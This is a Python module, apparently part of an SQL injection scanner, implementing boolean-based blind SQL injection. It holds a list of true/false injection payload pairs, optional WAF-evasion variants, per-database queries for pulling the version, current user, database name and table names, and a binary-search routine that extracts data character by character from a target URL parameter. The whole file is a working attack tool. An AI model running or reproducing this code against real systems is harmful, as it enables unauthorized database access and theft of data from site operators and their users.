"""
Technique: Boolean-Based Blind SQLi
-------------------------------------
No error messages visible. Uses true/false condition differences
in response to confirm injection and extract data bit by bit.

Detection logic:
  1. Send TRUE condition  → response A
  2. Send FALSE condition → response B
  3. If A ≠ B but A ≈ baseline → injectable

Data extraction: binary search on ASCII values (fast — log2(128) = 7 requests/char)
"""

import time
from ..core import request, compare_responses, R, G, Y, C, DIM, BOLD, RST
from ..tamper.engine import generate_variants

# Boolean payload pairs (true_condition, false_condition)
BOOLEAN_PAYLOAD_PAIRS = [
    # Classic
    ("' AND '1'='1'--",                  "' AND '1'='2'--"),
    ("' AND 1=1--",                       "' AND 1=2--"),
    ("\" AND \"1\"=\"1\"--",              "\" AND \"1\"=\"2\"--"),
    # Integer context
    (" AND 1=1--",                        " AND 1=2--"),
    (" AND 1=1#",                         " AND 1=2#"),
    # Parenthesis context
    ("') AND ('1'='1",                   "') AND ('1'='2"),
    (") AND (1=1)--",                     ") AND (1=2)--"),
    # Double parenthesis
    (")) AND ((1=1))--",                  ")) AND ((1=2))--"),
    # No quotes (numeric)
    (" AND 2>1--",                        " AND 2<1--"),
    # OR-based
    ("' OR '1'='1'--",                   "' OR '1'='2'--"),
    ("' OR 1=1--",                        "' OR 1=2--"),
    # LIKE-based
    ("' AND 'a' LIKE 'a'--",             "' AND 'a' LIKE 'b'--"),
    # Nested select
    ("' AND (SELECT 1)=1--",             "' AND (SELECT 1)=2--"),
    # NULL comparison
    ("' AND NULL IS NULL--",             "' AND NULL IS NOT NULL--"),
    # CASE-based
    ("' AND CASE WHEN 1=1 THEN 1 ELSE 0 END=1--", "' AND CASE WHEN 1=1 THEN 1 ELSE 0 END=0--"),
]

# Data extraction queries per DB
EXTRACTION_QUERIES = {
    "MySQL": {
        "version":  "SELECT VERSION()",
        "database": "SELECT DATABASE()",
        "user":     "SELECT USER()",
        "table_count": "SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE()",
        "first_table": "SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1",
    },
    "PostgreSQL": {
        "version":  "SELECT version()",
        "database": "SELECT current_database()",
        "user":     "SELECT current_user",
        "table_count": "SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='public'",
        "first_table": "SELECT tablename FROM pg_tables WHERE schemaname='public' LIMIT 1",
    },
    "MSSQL": {
        "version":  "SELECT @@VERSION",
        "database": "SELECT DB_NAME()",
        "user":     "SELECT SYSTEM_USER",
        "table_count": "SELECT COUNT(*) FROM information_schema.tables",
        "first_table": "SELECT TOP 1 table_name FROM information_schema.tables",
    },
    "Oracle": {
        "version":  "SELECT banner FROM v$version WHERE ROWNUM=1",
        "database": "SELECT global_name FROM global_name",
        "user":     "SELECT user FROM dual",
        "table_count": "SELECT COUNT(*) FROM all_tables",
        "first_table": "SELECT table_name FROM all_tables WHERE ROWNUM=1",
    },
    "SQLite": {
        "version":  "SELECT sqlite_version()",
        "table_count": "SELECT COUNT(*) FROM sqlite_master WHERE type='table'",
        "first_table": "SELECT tbl_name FROM sqlite_master WHERE type='table' LIMIT 1",
    },
    "generic": {
        "version":  "SELECT VERSION()",
        "database": "SELECT DATABASE()",
        "user":     "SELECT USER()",
    }
}


def _boolean_condition_payload(inject_base: str, condition: str, db: str = "MySQL") -> str:
    """
    Build a payload that tests a true/false condition.
    inject_base: the working injection point (e.g. "' AND ")
    condition: SQL boolean expression
    """
    return f"{inject_base}{condition}--"


def _char_condition(query: str, pos: int, val: int, db: str = "MySQL") -> str:
    """
    Build condition: ASCII(SUBSTRING((query), pos, 1)) > val
    Used for binary search extraction.
    """
    if db == "MSSQL":
        return f"ASCII(SUBSTRING(({query}),{pos},1))>{val}"
    elif db == "Oracle":
        return f"ASCII(SUBSTR(({query}),{pos},1))>{val}"
    else:
        return f"ASCII(SUBSTRING(({query}),{pos},1))>{val}"


def _find_working_pair(url: str, param: str, baseline: dict,
                        method: str, cookies: str, waf_name: str,
                        tamper: bool, verbose: bool) -> tuple:
    """
    Find a working boolean injection pair.
    Returns (true_payload, false_payload, inject_prefix) or (None, None, None).
    """
    for true_pl, false_pl in BOOLEAN_PAYLOAD_PAIRS:
        # Generate tampered variants
        true_variants  = generate_variants(true_pl, waf_name)  if tamper else [("raw", true_pl)]
        false_variants = generate_variants(false_pl, waf_name) if tamper else [("raw", false_pl)]

        for (tv_name, tv), (fv_name, fv) in zip(true_variants[:3], false_variants[:3]):
            if method.upper() == "GET":
                true_resp  = request(url, params={param: tv},  cookies=cookies)
                false_resp = request(url, params={param: fv},  cookies=cookies)
            else:
                true_resp  = request(url, method=method, data={param: tv},  cookies=cookies)
                false_resp = request(url, method=method, data={param: fv},  cookies=cookies)

            true_diff  = compare_responses(baseline, true_resp)
            false_diff = compare_responses(baseline, false_resp)

            # TRUE response should be similar to baseline, FALSE should differ
            true_similar  = true_diff["similarity"] > 0.85
            false_differs = false_diff["similarity"] < 0.75 or false_diff["size_diff"] != true_diff["size_diff"]

            if true_similar and false_differs:
                return (tv, fv, tv_name)

            # Also check: both differ from baseline but in DIFFERENT ways
            if (abs(true_diff["size_diff"]) != abs(false_diff["size_diff"]) and
                    abs(true_diff["size_diff"] - false_diff["size_diff"]) > 50):
                return (tv, fv, tv_name)

    return (None, None, None)


def _extract_char(url: str, param: str, query: str, pos: int,
                  inject_prefix: str, baseline_true_len: int,
                  method: str, cookies: str, db: str) -> str:
    """
    Binary search to extract a single character at position pos.
    Uses ~7 requests per character.
    """
    lo, hi = 32, 126  # printable ASCII range

    while lo < hi:
        mid = (lo + hi) // 2
        condition = _char_condition(query, pos, mid, db)
        payload = f"{inject_prefix}{condition}--"

        if method.upper() == "GET":
            resp = request(url, params={param: payload}, cookies=cookies)
        else:
            resp = request(url, method=method, data={param: payload}, cookies=cookies)

        # True = ASCII > mid → character is in upper half
        if abs(resp["body_length"] - baseline_true_len) < 100:
            lo = mid + 1  # true condition
        else:
            hi = mid      # false condition

    return chr(lo) if 32 <= lo <= 126 else "?"


def _extract_string(url: str, param: str, query: str,
                     inject_prefix: str, baseline_true_len: int,
                     method: str, cookies: str, db: str,
                     max_length: int = 64) -> str:
    """Extract a full string value using binary search per character."""
    result = ""
    for pos in range(1, max_length + 1):
        char = _extract_char(url, param, query, pos,
                              inject_prefix, baseline_true_len, method, cookies, db)
        if char == "?" or ord(char) < 32:
            break
        result += char
    return result


def run(url: str, param: str, baseline: dict,
        method: str = "GET", cookies: str = None,
        db_hint: str = None, waf_name: str = None,
        tamper: bool = False, extract: bool = True,
        verbose: bool = True) -> dict:

    results = {
        "technique": "boolean_blind",
        "vulnerable": False,
        "inject_payload": None,
        "extracted_data": {},
        "db_engine": db_hint,
        "requests_made": 0,
    }

    if verbose:
        print(f"\n  {C}[BOOLEAN BLIND]{RST} Testing {len(BOOLEAN_PAYLOAD_PAIRS)} "
              f"payload pairs on param: {Y}{param}{RST}")

    true_pl, false_pl, variant = _find_working_pair(
        url, param, baseline, method, cookies, waf_name, tamper, verbose
    )

    if not true_pl:
        if verbose:
            print(f"  {DIM}[-] Boolean blind: not vulnerable{RST}")
        return results

    results["vulnerable"] = True
    results["inject_payload"] = true_pl
    results["requests_made"] += len(BOOLEAN_PAYLOAD_PAIRS) * 2

    if verbose:
        print(f"\n  {R}{BOLD}[!!!] BOOLEAN BLIND CONFIRMED{RST}")
        print(f"        True payload  : {true_pl[:80]}")
        print(f"        False payload : {false_pl[:80]}")
        print(f"        Tamper        : {variant}")

    if not extract:
        return results

    # Need baseline for true condition length
    if method.upper() == "GET":
        true_resp = request(url, params={param: true_pl}, cookies=cookies)
    else:
        true_resp = request(url, method=method, data={param: true_pl}, cookies=cookies)
    baseline_true_len = true_resp["body_length"]

    # Extract inject prefix from working payload
    # e.g. "' AND 1=1--" → "' AND "
    inject_prefix = true_pl.replace("1=1--", "").replace("1=1#", "")

    db = db_hint or "MySQL"
    queries = EXTRACTION_QUERIES.get(db, EXTRACTION_QUERIES["generic"])

    if verbose:
        print(f"\n  {C}[*] Extracting data via binary search...{RST}")
        print(f"  {DIM}    (~7 requests per character){RST}\n")

    for data_type, query in list(queries.items())[:4]:
        if verbose:
            print(f"  [~] Extracting {data_type}...", end=" ", flush=True)

        extracted = _extract_string(
            url, param, query, inject_prefix,
            baseline_true_len, method, cookies, db, max_length=32
        )

        results["extracted_data"][data_type] = extracted
        results["requests_made"] += 32 * 7  # approx

        if verbose:
            print(f"{G}{extracted}{RST}")

    return results
